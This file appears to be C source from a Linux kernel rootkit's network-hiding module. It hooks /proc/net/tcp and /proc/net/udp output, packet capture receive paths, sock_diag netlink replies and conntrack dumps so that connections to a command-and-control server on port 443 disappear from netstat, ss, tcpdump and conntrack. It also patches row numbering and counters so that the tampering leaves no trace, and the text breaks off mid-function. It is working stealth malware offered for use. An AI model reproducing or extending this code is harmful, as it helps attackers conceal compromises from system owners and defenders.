#include "../include/core.h"
#include <linux/kprobes.h>
#include "../include/hiding_directory_def.h"
#include "../include/hiding_tcp.h"
#include "../ftrace/hook_helper.h"
#include <linux/unix_diag.h>
#include "../include/audit.h"
#include "../include/hidden_inodes.h"
#include "../include/hidden_pids.h"
#include "../include/selfdefense.h"
#include <net/af_unix.h>
#include <net/inet_hashtables.h>
#include <net/inet_timewait_sock.h>
#include <net/udp.h>
#include <linux/net.h>    /* sockfd_lookup / sockfd_put */
#include <linux/socket.h> /* struct user_msghdr */
#include <linux/nsproxy.h>
#include <net/net_namespace.h>
#if LINUX_VERSION_CODE < KERNEL_VERSION(3,19,0)
#define user_msghdr msghdr /* <3.19 has no struct user_msghdr */
#endif


#ifndef PORT
#define PORT 443
#endif

static asmlinkage long (*orig_tcp4_seq_show)(struct seq_file *seq, void *v);
static asmlinkage long (*orig_tcp6_seq_show)(struct seq_file *seq, void *v);
static asmlinkage long (*orig_udp4_seq_show)(struct seq_file *seq, void *v);
static asmlinkage long (*orig_udp6_seq_show)(struct seq_file *seq, void *v);
static int (*orig_tpacket_rcv)(struct sk_buff *skb, struct net_device *dev,
                                struct packet_type *pt, struct net_device *orig_dev);
static int (*orig_packet_rcv)(struct sk_buff *skb, struct net_device *dev,
                               struct packet_type *pt, struct net_device *orig_dev);

static const struct in6_addr ipv6_ip_ = YOUR_SRV_IPv6;
static __be32 cached_ipv4 = 0;

static inline void init_cached_ip(void) {
    if (unlikely(cached_ipv4 == 0))
        cached_ipv4 = in_aton(nch_c2_ip());
}

static inline bool is_hidden_port(u16 port) {
    return (port == PORT);
}

static inline bool is_hidden_ipv4(__be32 addr) {
    init_cached_ip();
    return (addr == cached_ipv4);
}

/* nf_conntrack_count reconciliation (critic finding): the ctnetlink and
 * /proc/net/nf_conntrack filters drop the C2 flows, but the global
 * counter keeps counting them — `count` exceeding the visible table is
 * a direct tamper oracle. filter_conntrack_messages records how many
 * entries the last dump removed; the sysctl read handler subtracts the
 * same delta. Snapshot semantics: each full dump overwrites the count. */
static atomic_t nch_ct_hidden = ATOMIC_INIT(0);

notrace int nch_conntrack_hidden_delta(void)
{
    return atomic_read(&nch_ct_hidden);
}
EXPORT_SYMBOL(nch_conntrack_hidden_delta);

static inline bool is_hidden_ipv6(const struct in6_addr *addr) {
    return ipv6_addr_equal(addr, &ipv6_ip_);
}
/* TIME_WAIT rows in /proc/net/tcp{,6} pass an inet_timewait_sock, NOT a
 * struct sock: it only shares sock_common at offset 0. Reading sock-only
 * fields (sk_socket, inet_sock, sk_mark) on a tw pointer dereferences
 * slab garbage (3.10 Oops: tcp4_seq_show -> should_hide_sock ->
 * sk_socket->type at 0x7, triggered by a closed C2 connection's
 * TIME_WAIT row). Match the tw by common family/address and tw_sport/
 * tw_dport directly; no sock-only fields. */
static notrace bool should_hide_twsk(const struct sock *sk)
{
    const struct inet_timewait_sock *tw = inet_twsk(sk);
    u16 sport = ntohs(tw->tw_sport);
    u16 dport = ntohs(tw->tw_dport);

    if (is_hidden_port(sport) || is_hidden_port(dport)) {
        bool peer_is_c2 = false;

        if (sk->sk_family == AF_INET) {
            peer_is_c2 = is_hidden_ipv4(tw->tw_rcv_saddr) ||
                         is_hidden_ipv4(tw->tw_daddr);
        } else if (sk->sk_family == AF_INET6) {
            peer_is_c2 = is_hidden_ipv6(&tw->tw_v6_rcv_saddr) ||
                         is_hidden_ipv6(&tw->tw_v6_daddr);
        }
        if (peer_is_c2)
            return true;
    }
    if (sk->sk_family == AF_INET) {
        if (is_hidden_ipv4(tw->tw_rcv_saddr) || is_hidden_ipv4(tw->tw_daddr))
            return true;
        {
            u32 c2addr = READ_ONCE(nch_c2_daddr);
            u16 c2port = READ_ONCE(nch_c2_dport);
            if (c2addr && c2port &&
                (tw->tw_daddr == c2addr || tw->tw_rcv_saddr == c2addr) &&
                (tw->tw_dport == c2port || tw->tw_sport == c2port))
                return true;
        }
    } else if (sk->sk_family == AF_INET6) {
        if (is_hidden_ipv6(&tw->tw_v6_rcv_saddr) || is_hidden_ipv6(&tw->tw_v6_daddr))
            return true;
    }
    return false;
}

/* True when the sun_path carried in a unix_diag UNIX_DIAG_NAME attribute
 * matches a hidden pattern. ss -x multi-dumps with UDIAG_SHOW_NAME and gives
 * us the path here; the socket's inode is NOT in the hidden-inode list (that
 * list is only filled from the audit path), so path matching is what hides
 * a pattern-named AF_UNIX listener from `ss -x`. The attribute is
 * rtattr-style: rta_len (aligned), rta_type, then the raw bytes. */
static notrace bool unix_addr_is_hidden(const struct sockaddr_un *name);

static notrace bool unix_diag_name_hidden(const struct nlmsghdr *nlh)
{
    int alen = (int)nlh->nlmsg_len - (int)NLMSG_LENGTH(sizeof(struct unix_diag_msg));
    struct rtattr *rta;

    if (alen <= 0)
        return false;
    rta = (struct rtattr *)((char *)NLMSG_DATA(nlh) +
                            NLMSG_ALIGN(sizeof(struct unix_diag_msg)));
    while (RTA_OK(rta, alen)) {
        if (rta->rta_type == UNIX_DIAG_NAME) {
            const char *name = (const char *)RTA_DATA(rta);
            int nlen = (int)RTA_PAYLOAD(rta);
            struct sockaddr_un tmp;

            if (nlen <= 0)
                return false;
            nlen = min(nlen, (int)sizeof(tmp.sun_path));
            memset(&tmp, 0, sizeof(tmp));
            /* UNIX_DIAG_NAME carries the raw address bytes: pathname
             * names start with '/', abstract names with '\0'. memcpy()
             * + strstr() on the raw bytes never matched abstract names
             * (search began at the NUL), so route both namespaces
             * through unix_addr_is_hidden like /proc/net/unix does. */
            memcpy(tmp.sun_path, name, nlen);
            if (unix_addr_is_hidden(&tmp))
                return true;
            return false;
        }
        rta = RTA_NEXT(rta, alen);
    }
    return false;
}

/* Register the socket inode in the raw hidden-socket table when the network
 * classifier hides this sock (e.g. a UDP bind on the hidden port).  Do not
 * use audit.c's hidden_socket_inodes: that set also contains every socket
 * owned by hidden/child PIDs, so reusing it in seq_fdinfo_open would deny
 * the control sockets of a probe running under a hidden process. */
static notrace void nch_track_hidden_sock(struct sock *sk)
{
    struct socket *sock;
    struct file *filp;

    if (!sk)
        return;
    sock = READ_ONCE(sk->sk_socket);
    if (!sock)
        return;
    filp = READ_ONCE(sock->file);
    if (!filp)
        return;
    nch_hidden_ino_add_sock(file_inode(filp));
}

static notrace bool should_hide_sock(struct sock *sk)
{
    struct inet_sock *inet;
    unsigned short sport, dport;
    
    if (!sk)
        return false;
    
    inet = inet_sk(sk);
    if (!inet)
        return false;
    
    init_cached_ip();
    
    sport = ntohs(inet->inet_sport);
    if (!sport && inet->inet_num &&
        (sk->sk_protocol == IPPROTO_UDP ||
         sk->sk_protocol == IPPROTO_UDPLITE))
        sport = inet->inet_num;   /* udp_lib_get_port sets inet_num first */
    dport = ntohs(inet->inet_dport);
    
    /* v8.5: port-only match hid EVERY 443 socket on the host — mass-hiding
     * inconsistent with bpf_hook's should_hide_socket_port (which requires
     * port AND (C2-IP or ANY-addr)). Align the two layers: a socket is
     * hidden only if the port matches AND the peer is the C2 (or an
     * unbound listener on the hidden port). */
    if (is_hidden_port(sport) || is_hidden_port(dport)) {
        bool peer_is_c2 = false, peer_is_any = false;
        /* ANY-addr hides a listener on the hidden port (our C2 listener
         * topology). TCP has no unbound-listener ambiguity: LISTEN is the
         * only state an ANY-addr socket sits in. A datagram socket (UDP,
         * ping) bound to ANY on the hidden port is the same topology —
         * there is no LISTEN state, sk_state stays TCP_CLOSE, so the old
         * LISTEN-only test left a hidden UDP :443 bind visible in
         * /proc/net/udp. Established third-party 443 flows (bound to a
         * real peer) must stay visible. */
        bool dgram = sk->sk_type == SOCK_DGRAM;
        if (sk->sk_family == AF_INET) {
            peer_is_c2 = is_hidden_ipv4(inet->inet_saddr) ||
                         is_hidden_ipv4(inet->inet_daddr);
            peer_is_any = ((sk->sk_state == TCP_LISTEN) || dgram) &&
                          (inet->inet_saddr == htonl(INADDR_ANY) ||
                           inet->inet_daddr == htonl(INADDR_ANY));
        } else if (sk->sk_family == AF_INET6) {
            peer_is_c2 = is_hidden_ipv6(&sk->sk_v6_rcv_saddr) ||
                         is_hidden_ipv6(&sk->sk_v6_daddr);
            peer_is_any = ((sk->sk_state == TCP_LISTEN) || dgram) &&
                          (ipv6_addr_any(&sk->sk_v6_rcv_saddr) ||
                           ipv6_addr_any(&sk->sk_v6_daddr));
        }
        if (peer_is_c2 || peer_is_any) {
            nch_track_hidden_sock(sk);
            return true;
        }
    }
    if (sk->sk_family == AF_INET) {
        if (is_hidden_ipv4(inet->inet_saddr) || is_hidden_ipv4(inet->inet_daddr)) {
            nch_track_hidden_sock(sk);
            return true;
        }
    }

    if (sk->sk_family == AF_INET6) {
        if (is_hidden_ipv6(&sk->sk_v6_rcv_saddr) || is_hidden_ipv6(&sk->sk_v6_daddr)) {
            nch_track_hidden_sock(sk);
            return true;
        }
    }

    /* v8.11 (F14): match by dynamic C2 IP:port stored at trigger time.
     * Covers ESTABLISHED transitions from softirq context where current->pid
     * is not the C2 process and PID-based BPF hooks miss the event. */
    if (sk->sk_family == AF_INET) {
        u32 c2addr = READ_ONCE(nch_c2_daddr);
        u16 c2port = READ_ONCE(nch_c2_dport);
        if (c2addr && c2port &&
            (inet->inet_daddr == c2addr || inet->inet_saddr == c2addr) &&
            (inet->inet_dport == c2port || inet->inet_sport == c2port)) {
            nch_track_hidden_sock(sk);
            return true;
        }
    }

    /* sk_mark set by trace.c:on_inet_sock_state at ESTABLISHED/CLOSE — fast path. */
    if ((READ_ONCE(sk->sk_mark) & NCH_SK_MARK) == NCH_SK_MARK) {
        nch_track_hidden_sock(sk);
        return true;
    }

    return false;
}

static notrace asmlinkage long hooked_tcp4_seq_show(struct seq_file *seq, void *v)
{
    struct sock *sk = v;
    bool hide;

    if (v == SEQ_START_TOKEN || sk == (void *)1)
        return orig_tcp4_seq_show(seq, v);

    if (unlikely(!sk || (unsigned long)sk < PAGE_SIZE))
        return orig_tcp4_seq_show(seq, v);
    /* 4.4+: SYN-RECV rows are passed as a request_sock with
     * sk_state == TCP_NEW_SYN_RECV (3.10 has no such state). */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,4,0)
    if (unlikely(sk->sk_state == TCP_NEW_SYN_RECV))
        return orig_tcp4_seq_show(seq, v);
#else
    {
        struct tcp_iter_state *sti = seq->private;
        if (sti && sti->state == TCP_SEQ_STATE_OPENREQ)
            return orig_tcp4_seq_show(seq, v);
    }
#endif
    /* sk_state rides in sock_common (offset 0 for both sock and tw). */
    if (unlikely(sk->sk_state == TCP_TIME_WAIT))
        hide = should_hide_twsk(sk);
    else
        hide = should_hide_sock(sk);

    if (hide) {
        /* tcp4_seq_show prints st->num as the sl column; the iterator
         * (listening_get_next/established_get_next) already incremented it
         * for this (hidden) entry. Decrement so the next visible entry
         * keeps the sl sequence contiguous -- a 0,1,2,4 gap is a one-liner
         * detector (awk contiguity check). tcp_iter_state is public in
         * <net/tcp.h> on every supported kernel (3.10..6.12). The
         * decrement persists across seq_read_iter refills and is
         * re-baselined by tcp_seek_last_pos's orig_num restore, so lseek
         * and multi-read() walks stay consistent. */
        struct tcp_iter_state *st = seq->private;

        if (st && st->num > 0)
            st->num--;
        return 0;
    }

    return orig_tcp4_seq_show(seq, v);
}

static notrace asmlinkage long hooked_tcp6_seq_show(struct seq_file *seq, void *v)
{
    struct sock *sk = v;
    bool hide;

    if (v == SEQ_START_TOKEN || sk == (void *)1)
        return orig_tcp6_seq_show(seq, v);

    if (unlikely(!sk || (unsigned long)sk < PAGE_SIZE))
        return orig_tcp6_seq_show(seq, v);
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,4,0)
    if (unlikely(sk->sk_state == TCP_NEW_SYN_RECV))
        return orig_tcp6_seq_show(seq, v);
#else
    {
        struct tcp_iter_state *sti = seq->private;
        if (sti && sti->state == TCP_SEQ_STATE_OPENREQ)
            return orig_tcp6_seq_show(seq, v);
    }
#endif
    if (unlikely(sk->sk_state == TCP_TIME_WAIT))
        hide = should_hide_twsk(sk);
    else
        hide = should_hide_sock(sk);

    if (hide) {
        /* tcp6_seq_ops shares tcp_seq_start/next/stop with tcp4
         * (tcp_ipv6.c only swaps ->show), so seq->private is the same
         * struct tcp_iter_state and the sl renumbering above applies
         * identically. */
        struct tcp_iter_state *st = seq->private;

        if (st && st->num > 0)
            st->num--;
        return 0;
    }

    return orig_tcp6_seq_show(seq, v);
}

static notrace asmlinkage long hooked_udp4_seq_show(struct seq_file *seq, void *v)
{
    struct sock *sk = v;
    
    if (v == SEQ_START_TOKEN || sk == (void *)1)
        return orig_udp4_seq_show(seq, v);
    
    if (unlikely(!sk || (unsigned long)sk < PAGE_SIZE))
        return orig_udp4_seq_show(seq, v);
    
    if (should_hide_sock(sk))
        return 0;
    
    return orig_udp4_seq_show(seq, v);
}

static notrace asmlinkage long hooked_udp6_seq_show(struct seq_file *seq, void *v)
{
    struct sock *sk = v;
    
    if (v == SEQ_START_TOKEN || sk == (void *)1)
        return orig_udp6_seq_show(seq, v);
    
    if (unlikely(!sk || (unsigned long)sk < PAGE_SIZE))
        return orig_udp6_seq_show(seq, v);
    
    if (should_hide_sock(sk))
        return 0;
    
    return orig_udp6_seq_show(seq, v);
}

/* Shared packet drop predicate for both AF_PACKET receive paths:
 * packet_rcv() serves ordinary SOCK_RAW/DGRAM readers (no RX ring),
 * tpacket_rcv() serves TPACKET_V1/V2/V3 RX-ring sockets. Hooking only
 * tpacket_rcv left tcpdump/scapy-style readers unfiltered. */
static notrace bool nch_packet_should_drop(struct sk_buff *skb,
                                            struct net_device *dev)
{
    struct iphdr *iph;
    struct ipv6hdr *ip6h;
    struct tcphdr *tcph;
    struct udphdr *udph;
    unsigned int hdr_len;

    if (unlikely(!skb || !dev))
        return false;
    if (skb_is_nonlinear(skb)) {
        if (in_irq() || skb_shared(skb))
            return false;
        if (skb_linearize(skb))
            return false;
    }

    if (skb->protocol == htons(ETH_P_IP)) {
        if (skb->len < sizeof(struct iphdr))
            return false;
        iph = ip_hdr(skb);
        if (is_hidden_ipv4(iph->daddr) || is_hidden_ipv4(iph->saddr))
            return true;
        hdr_len = iph->ihl * 4;
        if (iph->protocol == IPPROTO_TCP) {
            if (hdr_len < sizeof(struct iphdr) ||
                skb->len < hdr_len + sizeof(struct tcphdr))
                return false;
            tcph = (struct tcphdr *)((u8 *)iph + hdr_len);
            if ((is_hidden_port(ntohs(tcph->dest)) ||
                 is_hidden_port(ntohs(tcph->source))) &&
                (is_hidden_ipv4(iph->saddr) || is_hidden_ipv4(iph->daddr)))
                return true;
        } else if (iph->protocol == IPPROTO_UDP) {
            if (hdr_len < sizeof(struct iphdr) ||
                skb->len < hdr_len + sizeof(struct udphdr))
                return false;
            udph = (struct udphdr *)((u8 *)iph + hdr_len);
            if (is_hidden_port(ntohs(udph->dest)) ||
                is_hidden_port(ntohs(udph->source)))
                return true;
        }
    } else if (skb->protocol == htons(ETH_P_IPV6)) {
        if (skb->len < sizeof(struct ipv6hdr))
            return false;
        ip6h = ipv6_hdr(skb);
        if (is_hidden_ipv6(&ip6h->daddr) || is_hidden_ipv6(&ip6h->saddr))
            return true;
        if (ip6h->nexthdr == IPPROTO_TCP) {
            if (skb->len < sizeof(struct ipv6hdr) + sizeof(struct tcphdr))
                return false;
            tcph = (struct tcphdr *)((u8 *)ip6h + sizeof(*ip6h));
            if (is_hidden_port(ntohs(tcph->dest)) ||
                is_hidden_port(ntohs(tcph->source)))
                return true;
        } else if (ip6h->nexthdr == IPPROTO_UDP) {
            if (skb->len < sizeof(struct ipv6hdr) + sizeof(struct udphdr))
                return false;
            udph = (struct udphdr *)((u8 *)ip6h + sizeof(*ip6h));
            if (is_hidden_port(ntohs(udph->dest)) ||
                is_hidden_port(ntohs(udph->source)))
                return true;
        }
    }
    return false;
}

static notrace int hooked_tpacket_rcv(struct sk_buff *skb, struct net_device *dev,
                                       struct packet_type *pt, struct net_device *orig_dev)
{
    if (unlikely(!orig_tpacket_rcv))
        return NET_RX_DROP;
    if (nch_packet_should_drop(skb, dev))
        return NET_RX_DROP;
    return orig_tpacket_rcv(skb, dev, pt, orig_dev);
}

static notrace int hooked_packet_rcv(struct sk_buff *skb, struct net_device *dev,
                                     struct packet_type *pt, struct net_device *orig_dev)
{
    if (unlikely(!orig_packet_rcv))
        return NET_RX_DROP;
    if (nch_packet_should_drop(skb, dev))
        return NET_RX_DROP;
    return orig_packet_rcv(skb, dev, pt, orig_dev);
}

static notrace bool should_hide_inet_diag(struct inet_diag_msg *diag)
{
    u16 sport, dport;
    u32 c2a;
    u16 c2p;

    if (!diag)
        return false;

    sport = ntohs(diag->id.idiag_sport);
    dport = ntohs(diag->id.idiag_dport);

    /* Port alone is not enough: /proc/net/tcp (should_hide_sock) hides a
     * port match only when the peer is the C2 or the socket is bound to
     * ANY. TCP LISTEN and datagram (UDP/ping) sockets both sit in the
     * ANY-address topology; UDP has no LISTEN state (sk_state stays
     * TCP_CLOSE), so a LISTEN-only test left ss -unp showing a hidden
     * UDP :443 bind that /proc/net/udp correctly hid. A third-party
     * flow bound to a real peer must stay visible in both views. */
    if (is_hidden_port(sport) || is_hidden_port(dport)) {
        if (diag->idiag_family == AF_INET) {
            if (diag->idiag_state == TCP_LISTEN ||
                diag->id.idiag_src[0] == 0 || diag->id.idiag_dst[0] == 0)
                return true;
        } else if (diag->idiag_family == AF_INET6) {
            struct in6_addr *s6 = (struct in6_addr *)diag->id.idiag_src;
            struct in6_addr *d6 = (struct in6_addr *)diag->id.idiag_dst;
            if (diag->idiag_state == TCP_LISTEN ||
                ipv6_addr_any(s6) || ipv6_addr_any(d6))
                return true;
        }
    }

    if (diag->idiag_family == AF_INET) {
        if (is_hidden_ipv4(diag->id.idiag_src[0]) ||
            is_hidden_ipv4(diag->id.idiag_dst[0]))
            return true;
        c2a = READ_ONCE(nch_c2_daddr);
        c2p = READ_ONCE(nch_c2_dport);
        if (c2a && c2p) {
            if ((diag->id.idiag_dst[0] == c2a && diag->id.idiag_dport == c2p) ||
                (diag->id.idiag_src[0] == c2a && diag->id.idiag_sport == c2p))
                return true;
        }
    }

    else if (diag->idiag_family == AF_INET6) {
        struct in6_addr *src = (struct in6_addr *)diag->id.idiag_src;
        struct in6_addr *dst = (struct in6_addr *)diag->id.idiag_dst;
        if (is_hidden_ipv6(src) || is_hidden_ipv6(dst))
            return true;
    }

    return false;
}

notrace long filter_sock_diag_messages(unsigned char *buf, long len)
{
    bool hide;
    __u8 family;
    struct nlmsghdr *nlh;
    struct inet_diag_msg *diag_msg;
    unsigned char *pos = buf;
    unsigned char *out_pos = buf;
    long remaining = len;
    long new_len = 0;
    long msg_len;
    bool any_filtered = false;
    
    if (len <= 0 || len > 131072)
        return len;
    
    while (remaining >= sizeof(struct nlmsghdr)) {
        nlh = (struct nlmsghdr *)pos;
        
        if (!NLMSG_OK(nlh, remaining))
            break;
        if (nlh->nlmsg_len < sizeof(struct nlmsghdr))
            break;
        msg_len = (long)NLMSG_ALIGN(nlh->nlmsg_len);
        /* NLMSG_ALIGN rounds up to 4: a final message whose length is not
         * aligned would make the memmove/advance read past the buffer. */
        if (msg_len > remaining)
            break;
        /* Save the length before memmove: a left-shift copy can overwrite
         * the source nlmsghdr at pos; reading nlh->nlmsg_len afterwards
         * corrupts the next advance and leaves a malformed dump. */
        if (nlh->nlmsg_type == NLMSG_DONE || nlh->nlmsg_type == NLMSG_ERROR) {
            if (out_pos != pos)
                memmove(out_pos, pos, msg_len);
            out_pos += msg_len;
            new_len += msg_len;
            break;
        }
        hide = false;
        if (nlh->nlmsg_type == SOCK_DIAG_BY_FAMILY) {
            family = *((__u8 *)NLMSG_DATA(nlh));

            if (family == AF_INET || family == AF_INET6) {
                diag_msg = NLMSG_DATA(nlh);
                if (should_hide_inet_diag(diag_msg)) {
                    hide = true;
                    any_filtered = true;
                }
            } else if (family == AF_UNIX) {
                struct unix_diag_msg *udm = NLMSG_DATA(nlh);
                if ((udm->udiag_ino && is_inode_hidden(udm->udiag_ino)) ||
                    unix_diag_name_hidden(nlh)) {
                    hide = true;
                    any_filtered = true;
                }
            }
        }
        
        if (!hide) {
            if (out_pos != pos)
                memmove(out_pos, pos, msg_len);
            out_pos += msg_len;
            new_len += msg_len;
        }
        
        pos += msg_len;
        remaining -= msg_len;
    }
    
    if (any_filtered && new_len == 0) {
        struct nlmsghdr *done_msg = (struct nlmsghdr *)buf;
        int *status;
        u32 seq = done_msg->nlmsg_seq;

        if (len < (long)NLMSG_LENGTH(sizeof(int)))
            return 0;
        done_msg->nlmsg_len = NLMSG_LENGTH(sizeof(int));
        done_msg->nlmsg_type = NLMSG_DONE;
        done_msg->nlmsg_flags = NLM_F_MULTI;
        done_msg->nlmsg_seq = seq;
        done_msg->nlmsg_pid = 0;
        status = (int *)NLMSG_DATA(done_msg);
        *status = 0;
        return done_msg->nlmsg_len;
    }
    
    return new_len;
}

notrace long filter_conntrack_messages(unsigned char *buf, long len)
{
    struct nlmsghdr *nlh;
    unsigned char *pos = buf;
    unsigned char *out_pos = buf;
    long remaining = len;
    long new_len = 0;
    long hidden_count = 0;
    long msg_len;
    bool any_filtered = false;
    unsigned char *ip_bytes = (unsigned char *)&cached_ipv4;
    
    init_cached_ip();
    
    if (len <= 0 || len > 131072)
        return len;
    
    while (remaining >= sizeof(struct nlmsghdr)) {
        nlh = (struct nlmsghdr *)pos;
        
        if (!NLMSG_OK(nlh, remaining))
            break;
        if (nlh->nlmsg_len < sizeof(struct nlmsghdr))
            break;
        msg_len = (long)NLMSG_ALIGN(nlh->nlmsg_len);
        /* NLMSG_ALIGN rounds up to 4: a final message whose length is not
         * aligned would make the memmove/advance read past the buffer. */
        if (msg_len > remaining)
            break;
        /* Save the length before memmove: a left-shift copy can overwrite
         * the source nlmsghdr at pos; reading nlh->nlmsg_len afterwards
         * corrupts the next advance and leaves a malformed dump. */
        if (nlh->nlmsg_type == NLMSG_DONE || nlh->nlmsg_type == NLMSG_ERROR) {
            if (out_pos != pos)
                memmove(out_pos, pos, msg_len);
            out_pos += msg_len;
            new_len += msg_len;
            break;
        }
        bool hide = false;
        if ((nlh->nlmsg_type >> 8) == NFNL_SUBSYS_CTNETLINK) {
            unsigned char *search_pos = (unsigned char *)nlh;
            unsigned int search_len = nlh->nlmsg_len;
            unsigned int i;
            
            for (i = 0; i <= search_len - 4; i++) {
                if (memcmp(search_pos + i, ip_bytes, 4) == 0) {
                    hide = true;
                    any_filtered = true;
                    break;
                }
            }
            /* v6.19: C2_IP is frequently 127.0.0.1, which never appears in
             * conntrack (loopback is not tracked). Also match the hidden
             * port so the C2 flow is dropped from `conntrack -L`. */
            if (!hide) {
                u8 p_hi = (u8)(PORT >> 8), p_lo = (u8)(PORT & 0xff);
                for (i = 0; i + 1 < search_len; i++) {
                    if (search_pos[i] == p_hi && search_pos[i + 1] == p_lo) {
                        hide = true;
                        any_filtered = true;
                        break;
                    }
                }
            }
        }
        
        if (!hide) {
            if (out_pos != pos)
                memmove(out_pos, pos, msg_len);
            out_pos += msg_len;
            new_len += msg_len;
        } else {
            hidden_count++;
        }
        
        pos += msg_len;
        remaining -= msg_len;
    }
    
    /* nf_conntrack_count reconciliation: publish how many entries the
     * last full dump removed so the sysctl read handler can subtract
     * the same delta (see clear_taint_dmesg.c rewrite_conntrack_count). */
    atomic_set(&nch_ct_hidden, (int)hidden_count);
    
    if (any_filtered && new_len == 0) {
        struct nlmsghdr *done_msg = (struct nlmsghdr *)buf;
        int *status;
        u32 seq = done_msg->nlmsg_seq;

        if (len < (long)NLMSG_LENGTH(sizeof(int)))
            return 0;
        done_msg->nlmsg_len = NLMSG_LENGTH(sizeof(int));
        done_msg->nlmsg_type = NLMSG_DONE;
        done_msg->nlmsg_flags = NLM_F_MULTI;
        done_msg->nlmsg_seq = seq;
        done_msg->nlmsg_pid = 0;
        status = (int *)NLMSG_DATA(done_msg);
        *status = 0;
        return done_msg->nlmsg_len;
    }
    
    return new_len;
}

notrace long tcp_hiding_filter_netlink(int protocol, unsigned char *buf, long len)
{
    if (protocol == NETLINK_SOCK_DIAG)
        return filter_sock_diag_messages(buf, len);
    else if (protocol == NETLINK_NETFILTER)
        return filter_conntrack_messages(buf, len);
    
    return len;
}

/* Dump responses reach user space through netlink_unicast(), which is
 * already interposed for auditd. Filtering there (instead of sys_recvmsg,
 * which cannot sleep safely in the ftrace callback) covers `ss`, `netstat
 * -tunap` and anything else reading sock_diag directly from the kernel —
 * no /proc/net/tcp dependency.
 *
 * Returns: -1 = every message was hidden (caller drops the skb),
 *           0 = untouched, >0 = new skb length. */
notrace int nch_filter_diag_skb(struct sk_buff *skb)
{
    unsigned char *pos, *out;
    unsigned int remaining, new_len = 0;
    bool filtered = false;

    /* Never rewrite a buffer that is shared with another owner: the
     * netlink_unicast kprobe runs on every netlink caller, and cloned skbs
     * point at the same data as their original. Writing through them
     * corrupts the other socket (observed as random hangs under load). */
    if (!skb || skb_is_nonlinear(skb))
        return 0;
    if (skb_shared(skb) || skb_cloned(skb))
        return 0;
    if (skb->len < sizeof(struct nlmsghdr) || skb->len > 262144)
        return 0;

    /* Only SOCK_DIAG payloads share this wire format. Without this gate an
     * unrelated protocol's message whose nlmsg_type happens to equal
     * SOCK_DIAG_BY_FAMILY (e.g. RTM_NEWADDR) would be reclassified,
     * compacted, or replaced by NLMSG_DONE. */
    if (((struct nlmsghdr *)skb->data)->nlmsg_type != SOCK_DIAG_BY_FAMILY &&
        ((struct nlmsghdr *)skb->data)->nlmsg_type != NLMSG_DONE)
        return 0;
    pos = skb->data;
    out = skb->data;
    remaining = skb->len;

    while (remaining >= sizeof(struct nlmsghdr)) {
        struct nlmsghdr *nlh = (struct nlmsghdr *)pos;
        bool hide = false;
        unsigned int msg_len;

        if (!NLMSG_OK(nlh, remaining) || nlh->nlmsg_len < sizeof(struct nlmsghdr))
            break;
        msg_len = (unsigned int)NLMSG_ALIGN(nlh->nlmsg_len);
        /* NLMSG_ALIGN rounds up to 4: when the last message's length is not
         * aligned, the advance can exceed `remaining` by 1-3 and the unsigned
         * subtraction below would wrap to ~4G, walking past skb->data. */
        if (msg_len > remaining)
            break;
        /* Save msg_len before memmove: when out < pos the memmove can
         * overwrite the source nlmsghdr at pos, so reading nlh->nlmsg_len
         * afterwards corrupts the advance and leaves a malformed dump
         * (observed as ss "!!!Remnant of size ..."). */

        /* Terminate at the end marker, matching filter_sock_diag_messages().
         * Any bytes after DONE/ERROR are not part of the dump and must not be
         * copied into the trimmed skb. */
        if (nlh->nlmsg_type == NLMSG_DONE || nlh->nlmsg_type == NLMSG_ERROR) {
            if (out != pos)
                memmove(out, pos, msg_len);
            out += msg_len;
            new_len += msg_len;
            break;
        }

        if (nlh->nlmsg_type == SOCK_DIAG_BY_FAMILY &&
            nlh->nlmsg_len >= NLMSG_LENGTH(1)) {
            __u8 family = *((__u8 *)NLMSG_DATA(nlh));

            if ((family == AF_INET || family == AF_INET6) &&
                nlh->nlmsg_len >= NLMSG_LENGTH(sizeof(struct inet_diag_msg))) {
                if (should_hide_inet_diag((struct inet_diag_msg *)NLMSG_DATA(nlh))) {
                    hide = true;
                    filtered = true;
                }
            } else if (family == AF_UNIX &&
                       nlh->nlmsg_len >= NLMSG_LENGTH(sizeof(struct unix_diag_msg))) {
                struct unix_diag_msg *udm = (struct unix_diag_msg *)NLMSG_DATA(nlh);
                if ((udm->udiag_ino && is_inode_hidden(udm->udiag_ino)) ||
                    unix_diag_name_hidden(nlh)) {
                    hide = true;
                    filtered = true;
                }
            }
        }

        if (!hide) {
            if (out != pos)
                memmove(out, pos, msg_len);
            out += msg_len;
            new_len += msg_len;
        }


        pos += msg_len;
        remaining -= msg_len;
    }


    if (!filtered)
        return 0;
    if (new_len == 0)
        return -1;
    skb_trim(skb, new_len);
    return (int)new_len;
}

/* Dump responses never pass netlink_unicast(): netlink_dump() queues them
 * on the socket's receive queue via netlink_sendskb(). Filter them at
 * kretprobe time, once the dump callback has produced the skb. The queue
 * lock protects the walk. */
struct nch_nl_dump_ctx {
    struct sock *sk;
};

static int notrace nch_nl_dump_entry(struct kretprobe_instance *ri,
                                     struct pt_regs *regs)
{
    struct nch_nl_dump_ctx *c = (struct nch_nl_dump_ctx *)ri->data;

    c->sk = (struct sock *)regs->di;
    return 0;
}

/* Unicast sock_diag query whose only reply was hidden: turn it into a
 * matching NLMSG_ERROR(-ENOENT) so rtnl_talk() returns instead of blocking
 * for a reply that will never come. */
static notrace void nch_skb_make_error(struct sk_buff *skb, u32 portid)
{
    struct nlmsghdr orig, *nlh;
    struct nlmsgerr *err;
    size_t need = NLMSG_LENGTH(sizeof(struct nlmsgerr));

    if (!skb || skb->len < sizeof(struct nlmsghdr))
        return;
    nlh = (struct nlmsghdr *)skb->data;
    orig = *nlh;
    if (skb->len < need)
        skb_put(skb, need - skb->len);
    nlh->nlmsg_len = need;
    nlh->nlmsg_type = NLMSG_ERROR;
    nlh->nlmsg_flags = 0;
    nlh->nlmsg_seq = orig.nlmsg_seq;
    nlh->nlmsg_pid = portid;
    err = (struct nlmsgerr *)NLMSG_DATA(nlh);
    err->error = -ENOENT;
    err->msg = orig;
    skb_trim(skb, NLMSG_ALIGN(need));
}

static struct kretprobe nch_nl_dump_rp;
static unsigned int nch_nl_dump_missed;

static int notrace nch_nl_dump_ret(struct kretprobe_instance *ri,
                                   struct pt_regs *regs)
{
    struct nch_nl_dump_ctx *c = (struct nch_nl_dump_ctx *)ri->data;
    struct sock *sk = c->sk;
    struct sk_buff *skb, *tmp, *drop = NULL;
    unsigned long flags;

    (void)regs;
    if (!sk)
        return 0;
    if (sk->sk_protocol != NETLINK_SOCK_DIAG)
        return 0;

    if (nch_nl_dump_rp.kp.nmissed != nch_nl_dump_missed) {
